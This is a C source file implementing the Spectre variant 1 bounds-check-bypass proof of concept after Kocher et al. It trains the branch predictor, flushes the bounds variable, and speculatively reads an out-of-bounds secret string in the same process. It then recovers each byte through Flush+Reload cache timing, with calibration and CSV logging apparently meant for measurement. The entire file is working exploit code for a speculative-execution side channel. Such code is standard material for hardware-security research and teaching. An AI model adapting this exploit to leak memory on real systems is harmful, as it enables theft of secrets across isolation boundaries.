// Spectre variant 1 (bounds check bypass) in one process, after Kocher et al.
// (2019), Appendix A. victim() reads array1[x] only when x < array1_size; the
// attacker trains the branch with in-bounds x, flushes array1_size so the
// comparison resolves late, then passes an out-of-bounds x that points at a
// secret. The speculative load of array2[secret*4096] leaves a cache line
// that Flush+Reload finds.
// Usage: spectre_v1 [tries_per_byte] [csv_out]
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <x86intrin.h>

unsigned int array1_size = 16;
uint8_t pad1[64];
uint8_t array1[160] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16};
uint8_t pad2[64];
uint8_t array2[256 * 4096];
const char *secret = "The Magic Words are Squeamish Ossifrage.";
uint8_t temp = 0;

__attribute__((noinline)) void victim(size_t x) {
  if (x < array1_size) temp &= array2[array1[x] * 4096];
}

static int threshold;

static inline uint64_t time_load(volatile uint8_t *p) {
  unsigned aux;
  uint64_t t0 = __rdtscp(&aux);
  (void)*p;
  return __rdtscp(&aux) - t0;
}

static int cmp(const void *a, const void *b) { uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b; return x < y ? -1 : x > y; }

static int calibrate(void) {
  // median hit and miss latency for one cache line
  enum { N = 20001 };
  static uint64_t hit[N], miss[N];
  volatile uint8_t *p = &array2[0];
  for (int i = 0; i < N; i++) { (void)*p; _mm_mfence(); hit[i] = time_load(p); }
  for (int i = 0; i < N; i++) { _mm_clflush((void *)p); _mm_mfence(); miss[i] = time_load(p); }
  qsort(hit, N, sizeof hit[0], cmp); qsort(miss, N, sizeof miss[0], cmp);
  fprintf(stderr, "hit median %lu p99 %lu, miss median %lu p1 %lu\n", hit[N/2], hit[N*99/100], miss[N/2], miss[N/100]);
  return (int)((hit[N/2] + miss[N/2]) / 2);
}

// One attempt at one byte: returns per-value hit counts over `tries` rounds.
static void read_byte(size_t malicious_x, int tries, int counts[256]) {
  memset(counts, 0, 256 * sizeof(int));
  for (int t = tries; t > 0; t--) {
    for (int i = 0; i < 256; i++) _mm_clflush(&array2[i * 4096]);
    size_t training_x = t % array1_size;
    for (int j = 29; j >= 0; j--) {
      _mm_clflush(&array1_size);
      for (volatile int z = 0; z < 100; z++) {}
      // x = training_x on 5 of every 6 calls, malicious_x on the 6th, without a branch
      size_t x = ((j % 6) - 1) & ~0xFFFF;
      x = (x | (x >> 16));
      x = training_x ^ (x & (malicious_x ^ training_x));
      victim(x);
    }
    for (int i = 0; i < 256; i++) {
      int mix = ((i * 167) + 13) & 255; // visit lines in a scrambled order to defeat the stride prefetcher
      volatile uint8_t *p = &array2[mix * 4096];
      if (time_load(p) <= (uint64_t)threshold && mix != array1[t % array1_size]) counts[mix]++;
    }
  }
}

int main(int argc, char **argv) {
  int tries = argc > 1 ? atoi(argv[1]) : 100;
  FILE *csv = argc > 2 ? fopen(argv[2], "w") : NULL;
  memset(array2, 1, sizeof array2);
  threshold = calibrate();
  fprintf(stderr, "threshold %d cycles\n", threshold);
  size_t base = (size_t)(secret - (const char *)array1);
  size_t len = strlen(secret);
  int counts[256], correct = 0;
  if (csv) fprintf(csv, "index,secret,guess,top,second,counts\n");
  for (size_t k = 0; k < len; k++) {
    read_byte(base + k, tries, counts);
    int best = 0, second = 1;
    for (int i = 0; i < 256; i++) {
      if (counts[i] > counts[best]) { second = best; best = i; }
      else if (i != best && counts[i] > counts[second]) second = i;
    }
    if (best == (uint8_t)secret[k]) correct++;
    printf("%2zu want %c got %c (%d vs %d)\n", k, secret[k], best >= 32 && best < 127 ? best : '?', counts[best], counts[second]);
    if (csv) { fprintf(csv, "%zu,%d,%d,%d,%d,", k, (uint8_t)secret[k], best, counts[best], counts[second]);
      for (int i = 0; i < 256; i++) fprintf(csv, "%d%s", counts[i], i < 255 ? " " : "\n"); }
  }
  printf("correct %d of %zu\n", correct, len);
  if (csv) fclose(csv);
  return 0;
}
